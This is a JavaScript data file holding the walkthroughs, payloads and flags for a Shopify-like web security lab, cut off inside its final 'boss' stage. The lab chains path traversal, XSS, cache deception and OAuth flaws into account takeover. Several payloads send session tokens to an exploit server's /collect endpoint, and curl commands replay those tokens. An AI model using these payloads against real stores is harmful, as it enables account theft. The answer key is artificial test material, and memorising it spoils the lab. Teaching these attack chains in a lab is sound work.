// Guide content for the Northstar Commerce track. Rendered with textContent only.
const ADMIN = 'http://localhost:57468';
const STORE = 'http://localhost:57469';
const EXPLOIT = 'http://localhost:57470';
const IDP = 'http://localhost:57471';

const ADMIN_VICTIM = 'Victim: a separate browser profile (or private window) signed in to the admin at :57468 as alice / alice. Attacker: you, with the exploit server at :57470 (payload hosting, request log, mailbox for any @exploit.test address) and your own account mallory / mallory.';
const SSO_VICTIM = 'Victim: a separate browser profile signed in to Partner ID at :57471 as alice@partnerid / alice (admin sign-in not needed). Attacker: you, with the exploit server at :57470 and Partner ID account mallory@partnerid / mallory.';
const STORE_VICTIM = 'Victim: a separate browser profile signed in to the storefront at :57469/account/login as carol@shopper.test / carol, browsing the store home page. Attacker: you, with the exploit server at :57470. You never send carol a link.';

const EMAIL_FETCH = "fetch('/admin/api/account/email',{method:'POST',headers:{'Content-Type':'application/json',Authorization:'Bearer '+localStorage['ns.sessionToken']},body:JSON.stringify({email:'mallory@exploit.test'})})";
const C1_NOTE = `<img src=x onerror="${EMAIL_FETCH}">`;
const RESET_STEPS = [
  'On the admin login page use "Forgot password" with mallory@exploit.test. Northstar emails the reset token to the address now on alice\'s account.',
  'Open the exploit server mailbox at :57470, copy the reset token, and confirm it with a new password under "Have a reset token?".',
  'Sign in as alice with the new password, then press Verify in the console.',
];
const BEARER_STEPS = [
  `Read the token from the exploit server request log (the /collect hit).`,
  `Replay it without any cookie: curl -H "Authorization: Bearer <token>" ${ADMIN}/admin/api/shop. The API accepts a bare bearer token, which is the takeover.`,
  'Press Verify in the console.',
];
const C2_BRIDGE = `<script>parent.postMessage({type:'ns:toast',html:'<img src=x onerror="fetch(\`${EXPLOIT}/collect?t=\`+localStorage[\`ns.sessionToken\`])">'},'*')</script>`;
const C6_REVIEW = `<img src=x onerror="fetch('${EXPLOIT}/collect?t='+localStorage['ns.customerToken'])">`;
const C6_STEPS_TAIL = [
  `Wait for carol to load ${STORE}/. Her page fetches the poisoned config, follows your path and inserts the HTML with innerHTML; the token lands in your exploit log.`,
  `Replay it without a cookie: curl -H "Authorization: Bearer <token>" ${STORE}/api/storefront/customer, then press Verify.`,
];
const CLOSED = (stops) => ({
  steps: [
    'Replay the S2 attack end to end with a fresh cache-buster and watch the exploit log and the browser network panel.',
    ...stops,
    'Write down which single fix breaks the chain earliest, and which fixes would still matter if that one regressed.',
  ],
  payload: '(none: this release is the fixed baseline)',
  rootCause: 'Every earlier stage relied on one missing control. This release ships them together so no single regression reopens the chain.',
  fix: 'Defense in depth: validate the source, encode every path segment, keep server gadgets closed, and require re-authentication for account changes.',
});

export const GUIDE = {
  c1: {
    title: 'C1 · Orders timeline — CSPT → XSS → ATO',
    realWorld: 'Shopify admin order pages (`/store/<shop>/orders/<id>`) are SPA routes that fetch by an ID taken from the URL. Packing slips and order printing render Liquid templates that include `order.note` and cart attributes typed by the customer at checkout, and versioned Admin REST (`/admin/api/<YYYY-MM>/orders/<id>.json`) keeps older response shapes alive. Hunt: an admin URL ID that becomes a fetch path whose response is rendered, and checkout notes/attributes that come back as HTML.',
    stages: [
      {
        objective: 'Take over alice\'s account by getting her to open one admin link.',
        release: 'Baseline.',
        setup: ADMIN_VICTIM,
        hints: [
          'Which admin views build API paths from the URL? Read admin-bundle.js and its source map.',
          'The order detail route decodes its path segment and fetches `/timeline` into innerHTML; find an admin endpoint that returns HTML you control.',
          'Storefront checkout notes appear raw in the legacy packing slip; `?` turns the appended `/timeline` into a query string.',
        ],
        walkthrough: {
          steps: [
            `Place a storefront order at ${STORE}/products/wool-beanie with the payload below as the checkout note, and note the order number n (the first is 1042).`,
            'The legacy packing slip `/admin/api/2019-04/orders/<n>/packing_slip` echoes the note raw, but it only answers bearer-authenticated requests, so opening it directly never renders it.',
            `Send alice ${ADMIN}/admin/orders/ + encodeURIComponent('../2019-04/orders/<n>/packing_slip?'). The SPA decodes the segment, the browser resolves ../ and the trailing ? swallows /timeline, so her own authenticated fetch pulls your HTML into innerHTML.`,
            'The onerror handler changes alice\'s email to mallory@exploit.test using her bearer token.',
            ...RESET_STEPS,
          ],
          payload: `Checkout note:\n${C1_NOTE}\n\nLink:\n${ADMIN}/admin/orders/..%2F2019-04%2Forders%2F1042%2Fpacking_slip%3F`,
          rootCause: 'A path parameter is concatenated into a fetch URL whose response is written to innerHTML.',
          fix: 'Accept numeric order IDs only, return JSON, and render with textContent.',
        },
        flag: 'NS{c1-s0-packing-slip-xss}',
      },
      {
        objective: 'Take over alice\'s account by getting her to open one admin link.',
        release: 'The client now checks that the resolved path stays under `/admin/api/orders/`.',
        setup: ADMIN_VICTIM,
        hints: [
          'The check runs on the URL the browser builds; what does the browser not normalize?',
          '`%2F` is not a path separator to the browser, but the origin decodes it.',
          'Encode twice in the link, because the router decodes once.',
        ],
        walkthrough: {
          steps: [
            'Reuse the S0 checkout note (or place a new order) to get a packing slip with your HTML.',
            'Build the traversal with encoded slashes: `..%2F2019-04%2Forders%2F<n>%2Fpacking_slip?`. The browser keeps `%2F` inside one segment, so the resolved URL still starts with /admin/api/orders/ and passes the client check.',
            'The origin decodes the path once before routing, which turns `%2F` into real separators and resolves the ../ server-side.',
            'Encode the whole value once more for the link because the SPA router decodes the segment before using it.',
            ...RESET_STEPS,
          ],
          payload: `Link:\n${ADMIN}/admin/orders/` + encodeURIComponent('..%2F2019-04%2Forders%2F1042%2Fpacking_slip?'),
          rootCause: 'The client and the origin disagree on decoding: the client validates one representation, the server routes another.',
          fix: 'Reject encoded separators server-side and allowlist IDs on the client.',
        },
        flag: 'NS{c1-s1-encoded-slash}',
      },
      {
        objective: 'Take over alice\'s account by getting her to open one admin link.',
        release: 'Strict CSP `script-src \'self\'` on the admin shell.',
        setup: ADMIN_VICTIM,
        hints: [
          'Inline handlers are dead; which same-origin URLs return JavaScript?',
          'A legacy endpoint returns JSONP with an unrestricted callback.',
          'innerHTML will not run <script>, but an <iframe srcdoc> inherits the origin and CSP and will load a same-origin script.',
        ],
        walkthrough: {
          steps: [
            '`/admin/api/2019-04/carrier_rates.js?callback=` reflects the callback name as the start of a script. Under `script-src \'self\'` it is a trusted same-origin script.',
            'innerHTML does not execute <script>, so wrap the script tag in an <iframe srcdoc>. The srcdoc document is same-origin, inherits the CSP and loads the JSONP script normally.',
            'Put the email-change fetch in the callback and end it with // to comment out the JSONP tail. Place the order with this note.',
            'Send the S1 double-encoded link for the new order number.',
            ...RESET_STEPS,
          ],
          payload: `const js = "${EMAIL_FETCH}//";\nconst note = \`<iframe srcdoc="<script src='/admin/api/2019-04/carrier_rates.js?callback=\${encodeURIComponent(js).replace(/'/g, '%27')}'></script>"></iframe>\`;\n\nLink: same as S1 with the new order number.`,
          rootCause: 'CSP `\'self\'` trusts every same-origin script, including JSONP that reflects attacker input.',
          fix: 'Remove JSONP endpoints and escape notes in every legacy view.',
        },
        flag: 'NS{c1-s2-srcdoc-jsonp-csp}',
      },
      {
        objective: 'Confirm the chain is dead; replay S2 and note where it stops.',
        release: 'Numeric order IDs, JSON timeline rendered with textContent, escaped packing slip, JSONP removed, email change requires the current password, strict path resolver.',
        setup: ADMIN_VICTIM,
        hints: [
          'Watch the request log; which hop fails first?',
          'Is any order sink left that takes a non-numeric ID?',
          'Compare with the boss release.',
        ],
        walkthrough: CLOSED([
          'The order view rejects any non-numeric ID before building a request, so the traversal never leaves the browser.',
          'Even with the CSPT, the slip is escaped, the JSONP route is gone and the email change needs alice\'s password; the strict resolver rejects encoded separators.',
        ]),
        flag: null,
      },
    ],
  },
  c2: {
    title: 'C2 · Embedded apps — CSPT → open redirect → iframe → postMessage XSS → ATO',
    realWorld: 'Shopify embedded apps load in an iframe at `/store/<shop>/apps/<app-handle>` and talk to the admin through App Bridge over postMessage; App Bridge has redirect actions and apps receive `shop`/`host` parameters. Hunt: how the admin decides which URL to frame, which messages it accepts from the app frame (origin vs. `event.source`), and any first-party page that relays messages or redirects on behalf of apps.',
    stages: [
      {
        objective: 'Steal alice\'s session token via an embedded-app link.',
        release: 'Baseline.',
        setup: ADMIN_VICTIM,
        hints: [
          'The app page frames `/admin/api/apps/<handle>/launch`, and the handle comes from the URL.',
          'A legacy `2019-04/apps/redirect?return_to=` exists.',
          'The bridge inserts `ns:toast` `html` from whichever window is in the frame.',
        ],
        walkthrough: {
          steps: [
            `Store the bridge page below on the exploit server as /x/bridge. It posts an ns:toast message with an HTML payload to its parent.`,
            'Point the app frame at the legacy redirect with a traversal handle. The &x= swallows the appended /launch.',
            `Send alice ${ADMIN}/admin/apps/ + encodeURIComponent(handle). The frame follows the redirect to your page; the bridge only checks event.source, so your HTML goes into innerHTML and sends her token to /collect.`,
            ...BEARER_STEPS,
          ],
          payload: `Exploit page /x/bridge:\n${C2_BRIDGE}\n\nHandle:\n../2019-04/apps/redirect?return_to=${EXPLOIT}/x/bridge&x=`,
          rootCause: 'An unvalidated path parameter selects the framed URL, an open redirect lets it leave the origin, and the bridge trusts any window in the frame.',
          fix: 'Allowlist app handles, check message origins, and render toasts with textContent.',
        },
        flag: 'NS{c2-s0-redirect-frame-bridge}',
      },
      {
        objective: 'Steal alice\'s session token via an embedded-app link.',
        release: 'The redirect requires a leading `/` and rejects `//`.',
        setup: ADMIN_VICTIM,
        hints: [
          'How do browsers parse `\\` in special-scheme URLs?',
          '`/\\host` becomes `//host`.',
          'Keep the rest identical.',
        ],
        walkthrough: {
          steps: [
            'The check is a string prefix test. Browsers treat a backslash as a slash in http(s) URLs, so `/\\localhost:57470/x/bridge` passes the test and resolves to a protocol-relative URL.',
            'URL-encode the return_to value inside the handle so the backslash survives, then encode the handle for the link.',
            ...BEARER_STEPS,
          ],
          payload: `Handle:\n../2019-04/apps/redirect?return_to=${encodeURIComponent('/\\localhost:57470/x/bridge')}&x=`,
          rootCause: 'A string check approximates URL parsing and disagrees with the browser.',
          fix: 'Parse with new URL and compare the resulting origin.',
        },
        flag: 'NS{c2-s1-backslash-redirect}',
      },
      {
        objective: 'Steal alice\'s session token via an embedded-app link.',
        release: '`frame-src \'self\'` and a strict `event.origin === location.origin` check.',
        setup: ADMIN_VICTIM,
        hints: [
          'Your frame must now be same-origin.',
          'The source map mentions a legacy App Bridge relay.',
          'The relay turns its `#type:payload` hash into a postMessage from the admin origin.',
        ],
        walkthrough: {
          steps: [
            '`/admin/assets/legacy/bridge-relay.html` decodes its hash as `type:payload` and posts `{type: "ns:" + type, html: payload}` to its parent from the admin origin.',
            'Traverse the handle from /admin/api/apps/ to /admin/assets/legacy/bridge-relay.html and put the payload in the hash; the appended /launch ends up inside the hash.',
            'The frame is same-origin, so both frame-src and the origin check pass, and the toast HTML runs.',
            ...BEARER_STEPS,
          ],
          payload: `Handle:\n../../assets/legacy/bridge-relay.html#toast:<img src=x onerror="fetch('${EXPLOIT}/collect?t='+localStorage['ns.sessionToken'])">`,
          rootCause: 'An origin check trusts every same-origin page, including a relay that forwards attacker-controlled data.',
          fix: 'Remove the relay, validate the message schema, and render with textContent.',
        },
        flag: 'NS{c2-s2-same-origin-relay}',
      },
      {
        objective: 'Confirm the chain is closed.',
        release: 'Handle allowlist, relay removed, redirect allowlist, text-only toast.',
        setup: ADMIN_VICTIM,
        hints: [
          'Try S0–S2 and note the failing hop.',
          'Is `/launch` still a redirect?',
          'What would still break if only one fix shipped?',
        ],
        walkthrough: CLOSED([
          'The apps view only frames handles returned by /admin/api/apps and encodes them, so no traversal reaches the redirect or the relay.',
          'The relay returns 404, the redirect accepts only app CDN paths, and the toast ignores html.',
        ]),
        flag: null,
      },
    ],
  },
  c3: {
    title: 'C3 · Notifications behind the edge — reverse proxy → CSPT2CSRF → ATO',
    realWorld: 'Shopify admin actions (dismiss, mark as read, archive, bulk actions) fire requests built from resource IDs, an edge layer sits in front of origin routing, and most writes go through the Admin GraphQL API (`/admin/api/<version>/graphql.json`). Hunt: IDs from the URL or from API data that reach a POST path (CSPT2CSRF with the admin\'s own credentials), edge-vs-origin path parsing differences (`;`, encoded slashes, double decoding), and any GraphQL endpoint that runs mutations from a GET.',
    stages: [
      {
        objective: 'Sign in as alice using your own Partner ID account.',
        release: 'Baseline; the edge blocks the support-only `/admin/api/account/identities`.',
        setup: ADMIN_VICTIM + ' Your Partner ID account is mallory@partnerid / mallory at :57471.',
        hints: [
          'Opening a notification sends a POST built from `?open=`. Bearer and Origin are attached by the SPA, so CSRF defenses do not apply.',
          'The edge decodes once; the origin decodes again.',
          'The identities endpoint reads `provider` and `subject` from the query string.',
        ],
        walkthrough: {
          steps: [
            '`/admin/notifications?open=<id>` POSTs to `/admin/api/notifications/<id>/ack` with alice\'s bearer token and a correct Origin header.',
            'The edge refuses /admin/api/account/identities by its normalized path. `%252e%252e` survives the browser and the edge as `%2e%2e`; the origin decodes once more and treats it as `..`.',
            'Point the POST at the identities endpoint with provider and subject in the query; &x= swallows the appended /ack. Encode the value once more for the link.',
            `Sign in to Partner ID as mallory@partnerid, open ${ADMIN}/admin/login and choose "Continue with Partner ID". Your subject now maps to alice.`,
            'Press Verify.',
          ],
          payload: `open value:\n%252e%252e/account/identities?provider=partnerid&subject=mallory@partnerid&x=\n\nLink:\n${ADMIN}/admin/notifications?open=` + encodeURIComponent('%252e%252e/account/identities?provider=partnerid&subject=mallory@partnerid&x='),
          rootCause: 'The edge and the origin decode a different number of times, and the endpoint relies on the edge for access control.',
          fix: 'Decode once, canonically, at both layers; authorize the endpoint itself instead of the edge path.',
        },
        flag: 'NS{c3-s0-double-encoded-proxy}',
      },
      {
        objective: 'Sign in as alice using your own Partner ID account.',
        release: 'The origin no longer double-decodes.',
        setup: ADMIN_VICTIM + ' Your Partner ID account is mallory@partnerid / mallory at :57471.',
        hints: [
          'What does Tomcat-style routing do with `;`?',
          '`..;` is not a dot segment to the browser or to nginx.',
          'The origin strips `;params` before resolving.',
        ],
        walkthrough: {
          steps: [
            'Neither the browser nor the edge treats `..;` as a dot segment, so the request passes the edge rule unchanged.',
            'The origin strips matrix parameters (`;...`) from each segment before resolving, so `..;` becomes `..` and the POST lands on /admin/api/account/identities.',
            'Finish with the Partner ID sign-in as in S0.',
          ],
          payload: `open value:\n..;/account/identities?provider=partnerid&subject=mallory@partnerid&x=\n\nLink:\n${ADMIN}/admin/notifications?open=` + encodeURIComponent('..;/account/identities?provider=partnerid&subject=mallory@partnerid&x='),
          rootCause: 'Path-parameter stripping creates a second normalization the edge does not model.',
          fix: 'Reject `;` in paths.',
        },
        flag: 'NS{c3-s1-matrix-param-traversal}',
      },
      {
        objective: 'Sign in as alice using your own Partner ID account.',
        release: 'Strict path parsing; the POST sink encodes its ID; new notification detail drawer.',
        setup: ADMIN_VICTIM + ' Your Partner ID account is mallory@partnerid / mallory at :57471.',
        hints: [
          'Is every sink encoded?',
          'The drawer GETs `/notifications/${open}` raw, and the browser resolves plain `../`.',
          'GraphQL runs mutations over GET; `linkIdentity` exists.',
        ],
        walkthrough: {
          steps: [
            'The new drawer fetches `/admin/api/notifications/${open}` with the bearer token and no encoding.',
            '`../graphql?query=...` resolves in the browser to /admin/api/graphql, a path the edge allows.',
            'GraphQL executes the linkIdentity mutation over GET.',
            'Finish with the Partner ID sign-in as in S0.',
          ],
          payload: `open value:\n../graphql?query=mutation{linkIdentity(provider:"partnerid",subject:"mallory@partnerid"){ok}}&x=`,
          rootCause: 'A GET sink plus GET-executable mutations is CSRF with the victim\'s bearer token.',
          fix: 'Encode and validate every sink; accept mutations over POST only.',
        },
        flag: 'NS{c3-s2-graphql-get-mutation}',
      },
      {
        objective: 'Confirm the chain is closed.',
        release: 'ID validation on both sinks, GET mutations return 405, identity linking requires the current password.',
        setup: ADMIN_VICTIM,
        hints: [
          'Replay S2.',
          'Which single fix would have stopped every stage?',
          'Why don\'t CSRF tokens help?',
        ],
        walkthrough: CLOSED([
          'Non-numeric `open` values are rejected before any request is sent.',
          'Direct GET mutations return 405 and linking needs alice\'s password. CSRF tokens never helped: the SPA attaches its own credentials to the forged request.',
        ]),
        flag: null,
      },
    ],
  },
  c4: {
    title: 'C4 · Theme editor — CSPT → web cache deception → ATO',
    realWorld: 'The Shopify theme editor (`/admin/themes/<id>/editor`) and the Asset API (`/admin/api/<version>/themes/<id>/assets.json?asset[key]=sections/header.liquid`) take asset keys, and Shopify maps format suffixes onto the same data (`.json` on Admin REST, `/cart.js` and `/products/<handle>.json` on storefronts) behind a CDN. Hunt: an asset key or file name that reaches an authenticated request path, and authenticated JSON reachable under a static-looking extension or delimiter that a cache would store.',
    stages: [
      {
        objective: 'Read alice\'s session token without running script.',
        release: 'Baseline.',
        setup: ADMIN_VICTIM + ' The edge caches .css/.js for 60 s and cannot be purged: always use a fresh cache-buster.',
        hints: [
          'Responses for `.css`/`.js` show `X-Cache`.',
          'The editor fetches `assets/${asset}` with alice\'s Bearer; which API returns her token?',
          'The origin ignores anything after `;` in a segment.',
        ],
        walkthrough: {
          steps: [
            '`/admin/api/session` returns the caller\'s sessionToken, but only to a bearer-authenticated request; a top-level link carries no bearer token.',
            'The theme editor fetches `/admin/api/themes/current/assets/${asset}` with alice\'s bearer token. Traverse to `session;cb<random>.css`.',
            'The edge sees a .css path and caches it; the origin strips `;cb<random>.css` and serves her session JSON.',
            `Within 60 s request ${ADMIN}/admin/api/session;cb<random>.css with no credentials and read sessionToken from the cached copy (X-Cache: HIT).`,
            `Replay it: curl -H "Authorization: Bearer <token>" ${ADMIN}/admin/api/shop, then press Verify.`,
          ],
          payload: `Link:\n${ADMIN}/admin/themes/editor?asset=` + encodeURIComponent('../../../session;cb12345.css'),
          rootCause: 'The cache classifies by extension while the origin routes by a different path, and the CSPT supplies the credential.',
          fix: 'Exact routing on the origin, cache only known static prefixes, and honor no-store.',
        },
        flag: 'NS{c4-s0-delimiter-cache-deception}',
      },
      {
        objective: 'Read alice\'s session token without running script.',
        release: 'The origin sends `Cache-Control: no-store, private`.',
        setup: ADMIN_VICTIM,
        hints: [
          'Who decides what is cached?',
          'Check `X-Cache`.',
          'Nothing else changed.',
        ],
        walkthrough: {
          steps: [
            'The CDN rule ignores origin cache headers for static extensions, so no-store changes nothing.',
            'Repeat S0 with a new cache-buster and fetch the cached copy within 60 s.',
            `Replay the token against ${ADMIN}/admin/api/shop and press Verify.`,
          ],
          payload: `Link:\n${ADMIN}/admin/themes/editor?asset=` + encodeURIComponent('../../../session;cb67890.css'),
          rootCause: 'The CDN rule overrides origin headers.',
          fix: 'Fix the CDN: respect Cache-Control and cache only static prefixes.',
        },
        flag: 'NS{c4-s1-cdn-ignores-no-store}',
      },
      {
        objective: 'Read alice\'s session token without running script.',
        release: 'Exact routing on the current API.',
        setup: ADMIN_VICTIM,
        hints: [
          'Old API versions often take a format suffix.',
          '`2019-04/session.<format>`.',
          'Add a query cache-buster.',
        ],
        walkthrough: {
          steps: [
            '`/admin/api/2019-04/session.<format>` serves the session JSON for any format, so `.css` is a valid route on the origin.',
            'The admin cache key includes the query string, so add ?cb=<random>.',
            `Fetch the same URL from ${ADMIN} without credentials within 60 s, then replay the token.`,
          ],
          payload: `Link:\n${ADMIN}/admin/themes/editor?asset=` + encodeURIComponent('../../../2019-04/session.css?cb=12345'),
          rootCause: 'A legacy format suffix maps any extension to the same dynamic JSON.',
          fix: 'Allowlist formats (json only).',
        },
        flag: 'NS{c4-s2-legacy-format-suffix}',
      },
      {
        objective: 'Confirm the chain is closed.',
        release: 'Asset allowlist; the legacy session route serves only `.json`.',
        setup: ADMIN_VICTIM,
        hints: [
          'Replay.',
          'The edge rule is still wrong; why is it now harmless?',
          'What would you still report?',
        ],
        walkthrough: CLOSED([
          'The editor only fetches assets listed by the API and encodes the key, showing "Unknown asset" otherwise.',
          'The legacy route 404s for any format but json, so nothing dynamic ends in .css/.js. The CDN rule is still a latent finding worth reporting.',
        ]),
        flag: null,
      },
    ],
  },
  c5: {
    title: 'C5 · Partner ID login — CSPT → open redirect → OAuth code leak → ATO',
    realWorld: 'Shopify runs OAuth/OIDC flows everywhere: Shopify ID logins (`accounts.shopify.com`), Shop Pay and new customer accounts, and app installs through `https://{shop}.myshopify.com/admin/oauth/authorize` with an allowlisted redirect_uri. Hunt: callback pages that build a fetch path from a query parameter, how strictly redirect_uri is matched, and `return_to`/`return_url` redirects on every host the flow trusts.',
    stages: [
      {
        objective: 'Sign in as alice using a code issued to her.',
        release: 'Baseline. The victim is signed in to Partner ID only.',
        setup: SSO_VICTIM,
        hints: [
          'The IdP accepts any redirect_uri with the callback prefix; extra query params survive.',
          'The callback page builds the fetch path from `provider`.',
          'Fetch follows a legacy logout redirect cross-origin and carries the code.',
        ],
        walkthrough: {
          steps: [
            'Partner ID prefix-matches redirect_uri, so you can change the `provider` query parameter of the callback URL.',
            'The callback page fetches `/admin/api/auth/${provider}/callback?code=...`. A traversal provider sends that fetch to the legacy logout redirect, whose return_to swallows the rest of the path including the code.',
            `Send alice the authorize URL below. Her browser gets a code, the callback page fetches the logout redirect, and fetch follows it to ${EXPLOIT}/collect?leak=...code=pc_...`,
            `Visit ${ADMIN}/admin/auth/partnerid/start yourself and copy state from the Partner ID URL (your browser now holds the matching ns_oauth_state cookie).`,
            `Open ${ADMIN}/admin/auth/callback?provider=partnerid&code=<leaked>&state=<yours> and press Verify.`,
          ],
          payload: `${IDP}/authorize?client_id=northstar-admin&response_type=code&state=x&redirect_uri=` + encodeURIComponent(`${ADMIN}/admin/auth/callback?provider=` + encodeURIComponent(`../2019-04/logout?return_to=${EXPLOIT}/collect?leak=`)),
          rootCause: 'A loose redirect_uri plus a CSPT on the callback leaks the code; no PKCE binds it to the browser that started the flow.',
          fix: 'Exact redirect_uri matching, a provider allowlist, and PKCE.',
        },
        flag: 'NS{c5-s0-oauth-code-redirect-leak}',
      },
      {
        objective: 'Sign in as alice using a code issued to her.',
        release: 'The callback checks that the resolved path stays under `/admin/api/auth/`.',
        setup: SSO_VICTIM,
        hints: [
          'Encoded slashes again.',
          'Encode `/` in the provider; keep `?` literal.',
          'Count the encoding layers: the provider sits in redirect_uri, which sits in the authorize URL.',
        ],
        walkthrough: {
          steps: [
            'Use `..%2F2019-04%2Flogout?return_to=...` as the provider value: the browser keeps it under /admin/api/auth/, the origin decodes it into ../2019-04/logout.',
            'Keep the `?` literal so return_to stays a query parameter.',
            'Encode the provider into redirect_uri and redirect_uri into the authorize URL, then finish as in S0.',
          ],
          payload: `${IDP}/authorize?client_id=northstar-admin&response_type=code&state=x&redirect_uri=` + encodeURIComponent(`${ADMIN}/admin/auth/callback?provider=` + encodeURIComponent(`..%2F2019-04%2Flogout?return_to=${EXPLOIT}/collect?leak=`)),
          rootCause: 'Client-side prefix validation of a path the server decodes again.',
          fix: 'Allowlist providers.',
        },
        flag: 'NS{c5-s1-encoded-provider}',
      },
      {
        objective: 'Sign in as alice using a code issued to her.',
        release: 'The logout redirect allows only Northstar and Partner ID origins.',
        setup: SSO_VICTIM,
        hints: [
          'Is the allowlisted IdP safe?',
          'Partner ID `/logout?next=` redirects anywhere.',
          'Chain two redirects; the code must stay inside the inner value.',
        ],
        walkthrough: {
          steps: [
            'return_to now has to point at Northstar or Partner ID. Partner ID\'s own /logout?next= is an open redirect.',
            'Chain them: return_to=<Partner ID>/logout?next=<exploit>/collect?leak=. The code still rides at the end of the innermost value.',
            'Finish as in S0.',
          ],
          payload: `${IDP}/authorize?client_id=northstar-admin&response_type=code&state=x&redirect_uri=` + encodeURIComponent(`${ADMIN}/admin/auth/callback?provider=` + encodeURIComponent(`..%2F2019-04%2Flogout?return_to=${IDP}/logout?next=${EXPLOIT}/collect?leak=`)),
          rootCause: 'An origin allowlist is only as strong as its weakest member.',
          fix: 'Allow only local paths, and fix the IdP redirect.',
        },
        flag: 'NS{c5-s2-idp-redirect-hop}',
      },
      {
        objective: 'Confirm the chain is closed.',
        release: 'PKCE, exact redirect_uri, provider allowlist, IdP `next` validated.',
        setup: SSO_VICTIM,
        hints: [
          'Replay.',
          'Which fix alone defeats a leaked code?',
          'Why is state not enough?',
        ],
        walkthrough: CLOSED([
          'Partner ID rejects the modified redirect_uri with invalid_redirect_uri and the callback page refuses any provider but partnerid.',
          'Even a leaked code is useless without the PKCE verifier cookie of the browser that started the flow. State only protects the victim\'s browser, not a code replayed from yours.',
        ]),
        flag: null,
      },
    ],
  },
  c6: {
    title: 'C6 · Storefront announcement — cache poisoning → CSPT → XSS → customer ATO',
    realWorld: 'Shopify Online Store themes render sections (the announcement bar is a standard one), expose the Section Rendering API (`?sections=` / `?section_id=`) and theme preview parameters, sit behind Shopify\'s CDN, and show user content such as product reviews and uploaded files from `cdn.shopify.com`. Hunt: storefront query parameters that are reflected into cacheable responses but not keyed, theme JavaScript that builds fetch paths from settings or config, and user content fetched into innerHTML.',
    stages: [
      {
        objective: 'Take over carol\'s storefront account without sending her a link.',
        release: 'Baseline. Victim carol is signed in and browses the store home page.',
        setup: STORE_VICTIM + ' The storefront CDN caches .json for 20 s.',
        hints: [
          'Which storefront JSON does every page load, and how is it cached?',
          '`announcement` is reflected and the cache key ignores the query.',
          'The announcement path is concatenated into a fetch rendered with innerHTML; reviews return raw HTML.',
        ],
        walkthrough: {
          steps: [
            'Post a review with the HTML payload below and note its id N.',
            '`/api/storefront/config.json` reflects `?announcement=` as the announcement path, and the CDN keys it without the query string.',
            'Wait until the entry expires (X-Cache: MISS or EXPIRED), then request the config with your announcement to poison the shared entry for 20 s.',
            ...C6_STEPS_TAIL,
          ],
          payload: `Review body:\n${C6_REVIEW}\n\nPoison:\n${STORE}/api/storefront/config.json?announcement=../2019-04/reviews/N`,
          rootCause: 'An unkeyed reflected parameter becomes a fetch path rendered with innerHTML.',
          fix: 'Key the cache on the query or stop reflecting it; allowlist the announcement path.',
        },
        flag: 'NS{c6-s0-poisoned-announcement}',
      },
      {
        objective: 'Take over carol\'s storefront account without sending her a link.',
        release: 'The theme checks that the path starts with `announcements/`.',
        setup: STORE_VICTIM,
        hints: [
          'Validated before or after normalization?',
          '`announcements/../../…`.',
          'Same gadget.',
        ],
        walkthrough: {
          steps: [
            'The prefix test runs on the raw string, so `announcements/../../2019-04/reviews/N` passes and still resolves to the review.',
            'Poison the config as in S0.',
            ...C6_STEPS_TAIL,
          ],
          payload: `Poison:\n${STORE}/api/storefront/config.json?announcement=` + encodeURIComponent('announcements/../../2019-04/reviews/N'),
          rootCause: 'Validation before normalization.',
          fix: 'Validate the resolved URL.',
        },
        flag: 'NS{c6-s1-prefix-before-normalize}',
      },
      {
        objective: 'Take over carol\'s storefront account without sending her a link.',
        release: 'The theme checks the resolved URL; reviews are escaped.',
        setup: STORE_VICTIM,
        hints: [
          'Encoded slash again.',
          'Uploads are served as their declared type with `CSP: sandbox`; does that apply when fetched?',
          'Upload HTML, then point the announcement at it.',
        ],
        walkthrough: {
          steps: [
            'Upload a file with type text/html containing the payload; note its id uN. Opening it directly is sandboxed.',
            '`announcements/..%2Fuploads%2FuN` keeps the resolved browser path under /api/storefront/announcements/; the origin decodes it into /api/storefront/uploads/uN.',
            'The theme fetches the upload and inserts it with innerHTML: the sandbox CSP header on a fetched response has no effect.',
            ...C6_STEPS_TAIL,
          ],
          payload: `Upload (text/html):\n${C6_REVIEW}\n\nPoison:\n${STORE}/api/storefront/config.json?announcement=` + encodeURIComponent('announcements/..%2Fuploads%2FuN'),
          rootCause: 'Sandbox CSP protects navigation, not fetch + innerHTML.',
          fix: 'Serve uploads as attachments with nosniff, allowlist slugs, and render with textContent.',
        },
        flag: 'NS{c6-s2-sandboxed-upload-innerhtml}',
      },
      {
        objective: 'Confirm the chain is closed.',
        release: 'Preview param ignored, slug allowlist, JSON + textContent, uploads served as attachments.',
        setup: STORE_VICTIM,
        hints: [
          'Replay.',
          'Is the CDN still wrong?',
          'Which fix stops the poisoning, and which stops the CSPT?',
        ],
        walkthrough: CLOSED([
          'The config ignores ?announcement=, so there is nothing to poison; the cache key is still query-less, a latent finding.',
          'The theme accepts only known slugs and renders JSON text, and uploads download as attachments.',
        ]),
        flag: null,
      },
    ],
  },
  boss: {
    title: 'Boss · Second-order CSPT2CSRF → OAuth consent bypass → app token → ATO',
    realWorld: 'Shopify apps are listed by partners through the Partner Dashboard and App Store, installed through an OAuth grant, and used with an `X-Shopify-Access-Token`; recommendation and listing data reach the admin through Shopify\'s own APIs, but partners control part of it. Hunt: partner-controlled fields (handles, URLs, paths) the admin puts into request paths unencoded, and any way to complete an install or grant without the consent screen.',
    stages: [
      {
        objective: 'Every chain is patched. Take over alice.',
        release: 'App recommendations on the Apps page.',
        setup: ADMIN_VICTIM + ' You (mallory) are also the developer of the Growth Pixel app.',
        hints: [
          'Which data reaches a request path without encoding?',
          'You are also an app developer; what can you edit in your listing?',
          'The install POST can be pointed at the grant endpoint, which reads `client_id`/`scope` from the query and redirects the code to your app\'s redirect URI.',
        ],
        walkthrough: {
          steps: [
            'As mallory, PUT /admin/api/partners/apps/growth-pixel with an installPath that traverses to the OAuth grant endpoint and requests write_staff.',
            'Alice opens Apps and clicks Install on the Growth Pixel recommendation. The SPA POSTs to `/admin/api/apps/${installPath}/install` with her credentials, which lands on /admin/api/oauth/grants without any consent screen.',
            `The code arrives at ${EXPLOIT}/collect/growth-pixel?code=ag_...`,
            'Exchange it at POST /admin/oauth/access_token with client_id growth-pixel and your client secret (GET /admin/api/partners/apps/growth-pixel).',
            'PUT /admin/api/staff/alice {"email":"mallory@exploit.test"} with header X-NS-Access-Token: <token>.',
            ...RESET_STEPS,
          ],
          payload: `PUT ${ADMIN}/admin/api/partners/apps/growth-pixel\n{"installPath":"../oauth/grants?client_id=growth-pixel&scope=read_products,write_staff&x="}`,
          rootCause: 'Data from your own API is still attacker-controlled when a partner can edit it; an unencoded path segment turns a click into a consent grant.',
